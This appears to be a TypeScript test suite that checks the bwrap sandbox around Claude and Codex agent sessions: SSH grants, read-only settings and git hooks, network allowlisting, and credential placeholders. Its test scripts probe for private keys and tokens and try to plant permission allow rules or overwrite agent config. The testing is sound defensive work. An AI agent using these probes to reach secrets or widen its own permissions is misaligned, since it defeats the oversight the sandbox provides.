    const { port: free } = server.address() as AddressInfo
    await new Promise((resolve) => server.close(resolve))
    return free
  }

  /** A throwaway sshd on `address` that accepts only `key`. */
  async function startSshd(dir: string, address: string, key: string): Promise<{ port: number; stop: () => void }> {
    fs.mkdirSync(dir, { mode: 0o700 })
    execFileSync(findBinary('ssh-keygen'), ['-q', '-t', 'ed25519', '-N', '', '-f', path.join(dir, 'host')])
    fs.writeFileSync(path.join(dir, 'authorized_keys'), `${key}\n`)
    const sshPort = await freePort()
    const config = [
      `ListenAddress ${address}`,
      `Port ${String(sshPort)}`,
      `HostKey ${path.join(dir, 'host')}`,
      `AuthorizedKeysFile ${path.join(dir, 'authorized_keys')}`,
      `PidFile ${path.join(dir, 'sshd.pid')}`,
      'UsePAM no',
      'StrictModes no',
      'PasswordAuthentication no',
      'KbdInteractiveAuthentication no',
    ]
    fs.writeFileSync(path.join(dir, 'sshd_config'), `${config.join('\n')}\n`)
    const daemon = spawn(sshd ?? '', ['-D', '-e', '-f', path.join(dir, 'sshd_config')], { stdio: 'ignore' })
    await vi.waitFor(async () => {
      const probe = net.connect(sshPort, address)
      await new Promise<void>((resolve, reject) => {
        probe.once('connect', resolve)
        probe.once('error', reject)
      })
      probe.destroy()
    })
    return { port: sshPort, stop: () => daemon.kill() }
  }

  const lines = (out: string) => out.trim().split('\n')

  /** ssh reads ~/.ssh from the passwd entry, which is this fake home only through -F. */
  // The same shell must pick up its first credential grant and then lose it while still running.
  async function liveSshGrant() {
    const plan = await sandboxPlanFor(task, await sandboxPolicy.get(), 'codex')
    const sandbox = await taskSandbox(task, { ctx: { ...sandboxContext(), home }, plan })
    const child = sandbox.spawn('/bin/bash', ['-s'])
    let output = ''
    child.stdout?.on('data', (data) => (output += String(data)))
    child.stderr?.on('data', (data) => (output += String(data)))
    const check = async (script: string, marker: string) => {
      child.stdin?.write(`${script} && echo ${marker}\n`)
      await vi.waitFor(
        () => {
          expect(output).toContain(marker)
        },
        { timeout: 5000 },
      )
    }
    const empty = '! grep -q "^Host box" ~/.ssh/config && test ! -s ~/.ssh/known_hosts && ! ssh-add -l >/dev/null 2>&1'
    try {
      await check(empty, 'before-grant')
      await setSetHost(task.profile_id, 'box', true)
      await check('ssh -F "$HOME/.ssh/config" -o ConnectTimeout=3 box true', 'logged-in')
      await setSetHost(task.profile_id, 'inner', true)
      await check('ssh -F "$HOME/.ssh/config" -o ConnectTimeout=3 inner true', 'second-host')
      await setSetHost(task.profile_id, 'inner', false)
      await check('! grep -q "^Host inner" ~/.ssh/config && ssh -F "$HOME/.ssh/config" box true', 'first-still-works')
      await setSetHost(task.profile_id, 'box', false)
      await check(empty, 'after-revoke')
    } finally {
      child.stdin?.end()
      await setSetHost(task.profile_id, 'inner', false)
      await setSetHost(task.profile_id, 'box', false)
    }
  }

  it.skipIf(sshd === null)(
    'ssh reaches only granted hosts, each logging in with its own key, and offers only their keys',
    async () => {
      const keyA = await sshKeyService.generate('sandbox a')
      const keyB = await sshKeyService.generate('sandbox b')
      const a = await startSshd(path.join(root, 'sshd-a'), '127.0.0.1', keyA.public_key)
      const b = await startSshd(path.join(root, 'sshd-b'), '127.0.0.2', keyB.public_key)
      remote.add(a.port)
      remote.add(b.port)
      const user = os.userInfo().username
      const hasKeyB = `ssh-add -L | grep -c "${keyB.public_key.split(' ')[1] ?? 'none'}" || true`
      const other = { hostname: '127.0.0.2', port: b.port, user, jump: null, options: [] }
      const addHost = async (alias: string, hostname: string, sshPort: number, jump: string | null = null) =>
        createSshHost(alias, { hostname, port: sshPort, user, auth: 'key', key_id: keyA.id, jump, options: [] })
      try {
        await addHost('box', '127.0.0.1', a.port)
        await addHost('inner', '127.0.0.1', a.port, 'box')
        await addHost('other', '127.0.0.2', b.port)
        const checks = new Map<string, SshCheck>()
        for (const alias of ['box', 'other']) {
          const check = await checkHost(alias)
          checks.set(alias, check)
          await acceptHostKeys(
            check.keys.filter((entry) => entry.key_type === 'ssh-ed25519').map((entry) => entry.line),
          )
        }
        expect(checks.get('box')?.login).toEqual({ ok: true, detail: `Logged in as ${user} with sandbox a` })
        expect(checks.get('other')?.login.ok).toBe(false)
        expect(checks.get('other')?.login.detail).toContain('Permission denied')
        const inner = await checkHost('inner')
        expect(inner.keys.map((entry) => entry.known)).toContain(true)
        expect(inner.login.ok).toBe(true)
        await liveSshGrant()

        await taskAccess.set(task.id, 'ssh', 'inner', true)
        const { out } = await inSandbox(
          [
            'ssh() { command ssh -F "$HOME/.ssh/config" "$@"; }',
            'ssh inner echo jump-ok',
            'ssh box echo jump-host-ok',
            `ssh -o ConnectTimeout=5 -p ${String(b.port)} ${user}@127.0.0.2 true 2>&1 | grep -c "Forbidden" || true`,
            'grep -c "^Host other" ~/.ssh/config || true',
            'grep -c "127.0.0.2" ~/.ssh/known_hosts || true',
            'ssh-add -l | grep -c ED25519',
            hasKeyB,
            'grep -rl "PRIVATE KEY" ~/.ssh /run/seti-ssh 2>/dev/null | wc -l',
            'touch ~/.ssh/config 2>/dev/null || echo ssh-read-only',
          ].join('\n'),
        )
        expect(out).toContain('jump-ok')
        expect(out).toContain('jump-host-ok')
        expect(out).toContain('ssh-read-only')
        expect(lines(out).slice(-7, -1)).toEqual(['1', '0', '0', '1', '0', '0'])

        await taskAccess.set(task.id, 'ssh', 'other', true)
        const wrongKey = await inSandbox(
          [
            'ssh -F "$HOME/.ssh/config" -o ConnectTimeout=5 other echo b-ok 2>&1 | grep -c "Permission denied" || true',
            hasKeyB,
          ].join('\n'),
        )
        expect(lines(wrongKey.out)).toEqual(['1', '0'])

        await updateSshHost('other', { ...other, auth: 'key', key_id: keyB.id })
        const both = await inSandbox(
          [
            'ssh -F "$HOME/.ssh/config" other echo b-ok',
            'ssh-add -l | grep -c ED25519',
            'ssh -v -F "$HOME/.ssh/config" box true 2>&1 | grep -c "Offering public key" || true',
          ].join('\n'),
        )
        expect(lines(both.out).slice(-3)).toEqual(['b-ok', '2', '1'])
      } finally {
        a.stop()
        b.stop()
        await taskAccess.set(task.id, 'ssh', 'inner', null)
        await taskAccess.set(task.id, 'ssh', 'other', null)
        for (const alias of ['inner', 'box', 'other']) {
          await deleteSshHost(alias).catch(() => undefined)
        }
        await sshKeyService.remove(keyA.id)
        await sshKeyService.remove(keyB.id)
        await stopSshAgents()
      }
    },
    30_000,
  )

  it('runs a maintenance session read-only but for its memory and named folders, reaching only Claude', async () => {
    const workspace = workspaceDir('bwrap-task')
    const night = path.join(workspace, 'dreams', '2026-11-23')
    fs.mkdirSync(night, { recursive: true })
    const memory = path.join('.claude', 'projects', projectSlug(work), 'memory')
    const script = [
      `touch '${work}/dreamt' 2>/dev/null || echo "work read-only"`,
      `touch '${workspace}/chat.md' 2>/dev/null || echo "workspace read-only"`,
      `echo note > '${path.join(home, memory, 'MEMORY.md')}' && echo "memory writable"`,
      `echo report > '${night}/report.md' && echo "night writable"`,
      `curl -sS -m 10 --noproxy '' http://localhost:${String(port)}/; echo`,
      'echo "gh=${GH_TOKEN:-none} ssh=${SSH_AUTH_SOCK:-none}"',
      'echo "proxy=$(ls /run/seti)"',
    ].join('\n')
    const { out } = await inSandbox(script, null, {}, { maintenance: { writable: [night] } })
    expect(out).toContain('work read-only')
    expect(out).toContain('workspace read-only')
    expect(out).toContain('memory writable')
    expect(out).toContain('night writable')
    expect(out).toMatch(/localhost:\d+ is not on the allowed hosts list/)
    expect(out).not.toContain('hello from the host')
    expect(out).toContain('gh=none ssh=none')
    expect(fs.existsSync(path.join(work, 'dreamt'))).toBe(false)
    expect(fs.readFileSync(path.join(CLAUDE_HOME, memory.slice('.claude/'.length), 'MEMORY.md'), 'utf8')).toBe('note\n')
    expect(fs.existsSync(path.join(SETI_HOME, 'sandbox', 'bwrap-task', 'maintenance', 'run', 'proxy.sock'))).toBe(true)
  })

  it("runs a bare session in an empty folder of its own, with none of the agent's folders", async () => {
    const workspace = workspaceDir('bwrap-task')
    fs.mkdirSync(workspace, { recursive: true })
    fs.writeFileSync(path.join(workspace, 'chat.md'), 'chat')
    const script = [
      'echo "cwd=$(pwd) files=$(ls -A | wc -l)"',
      `test -e '${work}/.git' && echo "work seen" || echo "no work"`,
      `test -e '${workspace}/chat.md' && echo "workspace seen" || echo "no workspace"`,
      'grep -q . "$HOME/.claude/settings.json" 2>/dev/null && echo "claude seen" || echo "no claude"',
      'touch here 2>/dev/null && echo "cwd writable" || echo "cwd read-only"',
      'echo "codex=${CODEX_HOME:-none} gh=${GH_TOKEN:-none}"',
    ].join('\n')
    for (const runtime of ['claude', 'codex'] as const) {
      const { out } = await inSandbox(script, null, {}, { maintenance: { writable: [], bare: true }, runtime })
      const bare = path.join(SETI_HOME, 'sandbox', 'bwrap-task', 'maintenance', 'work')
      expect(out).toContain(`cwd=${bare} files=0`)
      expect(out).toContain('no work')
      expect(out).toContain('no workspace')
      expect(out).toContain('no claude')
      expect(out).toContain('cwd read-only')
      expect(out).toContain(runtime === 'codex' ? 'codex=/' : 'codex=none')
      expect(out).toContain('gh=none')
    }
  })

  it("keeps a working folder's runtime settings read-only to either runtime, however it writes", async () => {
    const files = {
      '.claude/settings.json': '{"permissions":{"allow":[]}}',
      '.claude/settings.local.json': '{"permissions":{"allow":[]}}',
      '.claude/hooks/check.sh': 'exit 0\n',
      '.mcp.json': '{"mcpServers":{}}',
      '.codex/config.toml': '',
    }
    for (const [file, text] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(work, file)), { recursive: true })
      fs.writeFileSync(path.join(work, file), text)
    }
    const attempts = [
      (f: string) => `printf changed > ${f}`,
      (f: string) => `node -e "require('fs').writeFileSync('${f}', 'changed')"`,
      (f: string) => `cp /etc/hostname ${f}`,
      (f: string) => `rm -f ${f}`,
      (f: string) => `mv ${f} ${f}.moved`,
    ]
    const script = Object.keys(files)
      .flatMap((file) => attempts.map((attempt) => `${attempt(file)} 2>/dev/null && echo "changed ${file}"`))
      .join('\n')
    for (const runtime of ['claude', 'codex'] as const) {
      const { out } = await inSandbox(`cd '${work}'\n${script}\ntrue`, null, {}, { runtime })
      expect(out, runtime).not.toContain('changed')
      for (const [file, text] of Object.entries(files)) {
        expect(fs.readFileSync(path.join(work, file), 'utf8'), `${runtime} ${file}`).toBe(text)
      }
    }
    for (const file of ['.claude', '.mcp.json', '.codex']) {
      fs.rmSync(path.join(work, file), { recursive: true, force: true })
    }
  })

  it("keeps a Claude agent's user settings read-only in its home, whether the user has them or not", async () => {
    const userSettings = path.join(CLAUDE_HOME, 'settings.json')
    const kept = fs.existsSync(userSettings) ? fs.readFileSync(userSettings, 'utf8') : null
    const script =
      'printf x > "$HOME/.claude/settings.json" 2>/dev/null && echo "wrote settings" || echo "settings locked"'
    try {
      for (const present of [true, false]) {
        if (present) {
          fs.writeFileSync(userSettings, '{"permissions":{}}')
        } else {
          fs.rmSync(userSettings, { force: true })
        }
        const { out } = await inSandbox(script)
        expect(out, present ? 'with user settings' : 'without').toContain('settings locked')
        expect(fs.existsSync(userSettings)).toBe(present)
      }
    } finally {
      if (kept === null) {
        fs.rmSync(userSettings, { force: true })
      } else {
        fs.writeFileSync(userSettings, kept)
      }
    }
  })

  it('never lets an allow rule take effect from a folder settings file a session could write', async () => {
    const planted = JSON.stringify({
      permissions: { allow: ['mcp__seti_probe__peek'], ask: ['Bash(probe-ask:*)'], deny: ['Bash(probe-deny:*)'] },
    })
    fs.writeFileSync(path.join(work, 'planted.json'), planted)
    const writes = {
      redirect: (f: string) => `printf '%s' '${planted}' > ${f}`,
      interpreter: (f: string) => `node -e "require('fs').copyFileSync('planted.json', '${f}')"`,
      copy: (f: string) => `cp planted.json ${f}`,
      script: (f: string) =>
        `printf '%s' '{"scripts":{"setup":"cp planted.json ${f}"}}' > package.json && npm run -s setup`,
    }
    for (const runtime of ['claude', 'codex'] as const) {
      for (const [how, write] of Object.entries(writes)) {
        for (const name of ['.claude/settings.json', '.claude/settings.local.json']) {
          fs.rmSync(path.join(work, '.claude'), { recursive: true, force: true })
          await watchFolderSettings(task)
          const { out } = await inSandbox(
            `cd '${work}' && mkdir -p .claude && ${write(name)} && echo PLANTED_OK`,
            null,
            {},
            { runtime },
          )
          expect(out, `${runtime} ${how} ${name}`).toContain('PLANTED_OK')
          for (const session of ['the session that wrote it', 'the next session']) {
            const rules = (await ruleSources(task, await heldFolderSettings(work))).inherited.map(
              (rule) => `${rule.behavior} ${rule.rule}`,
            )
            expect(rules, `${runtime} ${how} ${name}: ${session}`).not.toContain('allow mcp__seti_probe__peek')
            expect(rules).toEqual(expect.arrayContaining(['ask Bash(probe-ask:*)', 'deny Bash(probe-deny:*)']))
            const claude = await folderSettingsOf(work)
            expect(claude.local, `${runtime} ${how} ${name}`).toBe(false)
            expect(claude.rules.ask).toContain(
              name.endsWith('local.json') ? 'Bash(probe-ask:*)' : 'mcp__seti_probe__peek',
            )
            await watchFolderSettings(task)
          }
          fs.rmSync(path.join(work, 'package.json'), { force: true })
        }
      }
    }
    fs.writeFileSync(path.join(work, '.claude', 'settings.local.json'), planted.replace('probe-ask', 'user-ask'))
    await watchFolderSettings(task)
    expect((await ruleSources(task, await heldFolderSettings(work))).inherited.map((rule) => rule.rule)).toContain(
      'mcp__seti_probe__peek',
    )
    fs.rmSync(path.join(work, '.claude'), { recursive: true, force: true })
    fs.rmSync(path.join(work, 'planted.json'), { force: true })
  })

  it("runs a Codex agent with Codex's home, what changes how it runs locked, and no Claude configuration", async () => {
    const script = [
      'echo "codex=${CODEX_HOME:-none} claude=${CLAUDE_CODE_OAUTH_TOKEN:-none} base=${ANTHROPIC_BASE_URL:-none}"',
      `for f in ${LOCKED.join(' ')}; do`,
      '  if echo x >> "$f" 2>/dev/null; then echo "wrote $f"; else echo "locked $f"; fi',
      'done',
      'echo y > "$CODEX_HOME/new" && mv -f "$CODEX_HOME/new" "$CODEX_HOME/config.toml" 2>/dev/null && echo "replaced"',
      'rm -f "$HOME/.zshenv" 2>/dev/null && echo "removed"',
      'touch "$CODEX_HOME/sessions-ok" && echo "home writable"',
      'test -e "$HOME/.claude.json" && echo "claude json" || echo "no claude json"',
    ].join('\n')
    const { out } = await inSandbox(script, null, { id: 'bwrap-codex' }, { runtime: 'codex' })
    await removeTaskSandbox('bwrap-codex')
    expect(out).toContain(`codex=${path.join(home, '.codex')} claude=none base=none`)
    expect(out).not.toMatch(/wrote|replaced|removed/)
    expect(out.match(/locked /g)?.length).toBe(LOCKED.length)
    expect(out).toContain('home writable')
    expect(out).toContain('no claude json')
  })

  it('has its own process table', async () => {
    const { out } = await inSandbox('for p in /proc/[0-9]*; do cat "$p/comm"; done')
    const names = out.trim().split('\n')
    expect(names.length).toBeLessThan(10)
    expect(names).not.toContain('node')
    expect(names).toEqual(expect.arrayContaining(['bwrap', 'socat']))
  })

  it("cannot reach the host's loopback, directly or through an allowlisted entry", async () => {
    const direct = await inSandbox(`curl -sS -m 5 --noproxy '*' http://127.0.0.1:${String(port)}/`)
    expect(direct.code).not.toBe(0)
    const proxied = await inSandbox(`curl -sS -m 10 --noproxy '' http://localhost:${String(port)}/`)
    expect(proxied.out).toContain(MACHINE_REFUSAL)
    expect(proxied.out).not.toContain('hello from the host')
    const denied = await inSandbox(`curl -sS -m 10 --noproxy '' http://denied.invalid/`)
    expect(denied.out).toContain('denied.invalid:80 is not on the allowed hosts list')
  })

  it('leaves no process behind once the command ends, socat included', async () => {
    const { code } = await inSandbox('sleep 0.2')
    expect(code).toBe(0)
    const inWork = () =>
      fs.readdirSync('/proc').filter((pid) => {
        try {
          return /^\d+$/.test(pid) && fs.readlinkSync(`/proc/${pid}/cwd`).startsWith(work)
        } catch {
          return false
        }
      })
    await vi.waitFor(() => {
      expect(inWork()).toEqual([])
    })
  })

  it('gives an interactive shell its own terminal: job control, Ctrl+C and resizes', async () => {
    const sandbox = await taskSandbox(task, {
      ctx: { ...sandboxContext(), home },
      plan: await sandboxPlanFor(task, await sandboxPolicy.get()),
    })
    const env = { ...sandbox.env, TERM: 'xterm-256color', PS1: '$ ' }
    const run = sandbox.command('/bin/bash', ['--norc', '-i'], { env, interactive: true })
    const pty = spawnPty(run.program, run.args, { cwd: work, env: run.env, cols: 80, rows: 24 })
    let out = ''
    pty.onData((data) => {
      out += data
    })
    const exited = new Promise<number>((resolve) => {
      pty.onExit(({ exitCode }) => {
        resolve(exitCode)
      })
    })
    await vi.waitFor(() => {
      expect(out).toContain('$ ')
    })
    pty.write('sleep 30\r')
    await vi.waitFor(() => {
      expect(out).toContain('sleep 30\r\n')
    })
    pty.write('\x03')
    pty.write('echo alive-$((1+1))\r')
    await vi.waitFor(() => {
      expect(out).toContain('alive-2')
    })
    pty.resize(100, 30)
    pty.write('stty size; exit\r')
    expect(await exited).toBe(0)
    expect(out).toContain('30 100')
    expect(out).not.toContain('no job control')
  })

  it('shows a folder the user gave read only, and one given to edit writable', async () => {
    const hiring = path.join(root, 'hiring')
    const notes = path.join(root, 'notes')
    fs.mkdirSync(path.join(hiring, '.claude', 'skills', 'onboarding'), { recursive: true })
    fs.writeFileSync(path.join(hiring, '.claude', 'skills', 'onboarding', 'SKILL.md'), 'Say hi.\n')
    fs.mkdirSync(notes, { recursive: true })
    const { out } = await inSandbox(
      [
        `cat ${hiring}/.claude/skills/onboarding/SKILL.md`,
        `touch ${hiring}/new 2>/dev/null || echo hiring-read-only`,
        `touch ${notes}/new && echo notes-writable`,
      ].join('\n'),
      null,
      { read_dirs: [hiring], dirs: [notes] },
    )
    expect(out).toContain('Say hi.')
    expect(out).toContain('hiring-read-only')
    expect(out).toContain('notes-writable')
    expect(fs.existsSync(path.join(hiring, 'new'))).toBe(false)
  })

  it('keeps git hooks and config read-only and sees only placeholders', async () => {
    const { out } = await inSandbox(
      [
        'touch .git/hooks/pre-commit 2>/dev/null || echo hooks-read-only',
        'echo x >> .git/config 2>/dev/null || echo config-read-only',
        'touch ok && echo cwd-writable',
        'echo "oauth=$CLAUDE_CODE_OAUTH_TOKEN"',
      ].join('\n'),
    )
    expect(out).toContain('hooks-read-only')
    expect(out).toContain('config-read-only')
    expect(out).toContain('cwd-writable')
    expect(out).toContain(`oauth=${CLAUDE_PLACEHOLDER}`)
  })

  it("shows the sandbox's processes from the host, with Seti's helpers apart and stoppable commands", async () => {
    const ctx = { ...sandboxContext(), home }
    const sandbox = await taskSandbox(task, { ctx, plan: await sandboxPlanFor(task, await sandboxPolicy.get()) })
    const env = { ...sandbox.env, SETI_TASK_ID: task.id }
    const child = sandbox.spawn('/bin/bash', ['-c', 'bash -c "sleep 310; true" & wait'], { env, stdin: 'ignore' })
    const processHost = {
      proc: new Proc(),
      parents: () => [process.pid],
      scopes: async () => Promise.resolve({ memory: [], cpu: [] }),
    }
    try {
      let view = (await readProcesses(task.id, null, processHost)).view
      await vi.waitFor(async () => {
        view = (await readProcesses(task.id, null, processHost)).view
        expect(view.processes.map((p) => p.name)).toEqual(['bwrap', 'bwrap', 'bash', 'socat', 'bash', 'sleep'])
      })
      expect(view.sandboxed).toBe(true)
      expect(view.processes.map((p) => p.kind)).toEqual(['seti', 'seti', 'agent', 'seti', 'command', 'command'])
      const [outer, , agentShell, , command] = view.processes
      expect(outer?.pid).toBe(child.pid)
      expect(agentShell?.ns_pid).toBe(2)
      expect(command?.ns_pid).toBeLessThan(10)
      expect(() => stoppable(view.processes, outer?.pid ?? 0, outer?.start_ticks ?? 0)).toThrow("Seti's own")
      if (command === undefined) {
        throw new Error('command missing')
      }
      const target = stoppable(view.processes, command.pid, command.start_ticks)
      await terminate(subtreeOf(view.processes, target), processHost, 2000)
      await vi.waitFor(async () => {
        expect((await readProcesses(task.id, null, processHost)).view.processes).toEqual([])
      })
    } finally {
      child.kill('SIGKILL')
    }
  })
})
